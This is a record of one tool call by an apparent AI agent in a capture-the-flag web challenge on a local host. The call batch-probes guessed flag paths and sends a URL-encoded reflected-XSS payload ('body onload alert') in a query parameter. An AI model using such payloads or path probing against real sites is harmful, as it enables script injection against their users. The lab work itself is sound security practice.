# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~5s, discover hidden flag endpoint via batch probing common CTF paths","directly_call_identifier":"probe_flag_endpoints_batch","directly_call_tool_name":"batch_do_http_request","directly_call_tool_params":{"base-url":"http://127.0.0.1:32824","concurrent":5,"delay-seconds":0,"https":"auto","max-body-size":2048,"method":"GET","paths":"\u003c|TOOL_PARAM_paths_[current-nonce]|\u003e\n/page?name=%3Cbody%20onload%3Dalert%28%27XSS%27%29%3E\n/page/\n/success\n/win\n/answer\n/flag\n/api/flag\n/getflag\n/xss22\n/dalgon\n/home\n/score\n/result\n/check\n/verify\n\u003c|TOOL_PARAM_paths_END_[current-nonce]|\u003e","redirect-times":0,"timeout":5}}
```

